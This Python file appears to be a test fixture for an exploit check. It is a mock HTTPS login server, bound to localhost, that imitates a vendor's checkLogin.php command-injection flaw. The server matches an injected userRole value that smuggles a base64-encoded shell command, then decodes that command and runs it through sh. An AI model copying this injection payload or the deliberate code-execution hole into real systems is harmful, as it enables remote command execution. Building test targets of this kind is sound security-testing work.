#!/usr/bin/env python3
"""A made-up stock grinder for stock.py's check: an HTTPS server whose login takes the role field as the
vendor's checkLogin.php builds its command around it, and runs what follows the quote, with no sudo.
It prints how many logins it was asked. Nothing here reaches a grinder; the vendor's own checkLogin.php
is tried by proof/run.sh.

  python3 -I grinder.py CERT KEY PORT
"""

import base64
import json
import re
import signal
import ssl
import subprocess
import sys
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

stop = threading.Event()
for given in (signal.SIGTERM, signal.SIGINT):
    signal.signal(given, lambda *_: stop.set())

ROLE = re.compile(r"x'; echo (\S+) \| base64 -d \| sudo sh; '")


class Login(BaseHTTPRequestHandler):
    def do_POST(self):
        global asked
        asked += 1
        try:
            role = json.loads(self.rfile.read(int(self.headers["Content-Length"])))["userRole"]
        except (ValueError, KeyError):
            self.reply(400, {"console": "Missing parameter!"})
            return
        found = ROLE.fullmatch(role)
        if self.path != "/rest_api/login" or not found:
            self.reply(400, {"success": False})
            return
        # checkLogin() hands the command it built to a shell, and answers once it has run: its own
        # command first, here one that fails as sqlite3 does for a role it has no row for, then what
        # the quote let in. On the grinder sudo is the web server's to use; here it is left out.
        subprocess.run(["/bin/sh", "-c", "false 'select value where key=\"Role.x'; echo %s | base64 -d | sh; '\";'" % found.group(1)],
                       capture_output=True, timeout=30)
        self.reply(200, {"success": False, "errorCode": 1})

    def reply(self, status, body):
        data = json.dumps(body).encode()
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def log_message(self, *args):
        pass


asked = 0
context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
context.load_cert_chain(sys.argv[1], sys.argv[2])
server = ThreadingHTTPServer(("127.0.0.1", int(sys.argv[3])), Login)
server.socket = context.wrap_socket(server.socket, server_side=True)
threading.Thread(target=server.serve_forever, kwargs={"poll_interval": 0.5}, daemon=True).start()
print("listening", flush=True)
try:
    stop.wait()
finally:
    print("logins asked: %d" % asked, flush=True)
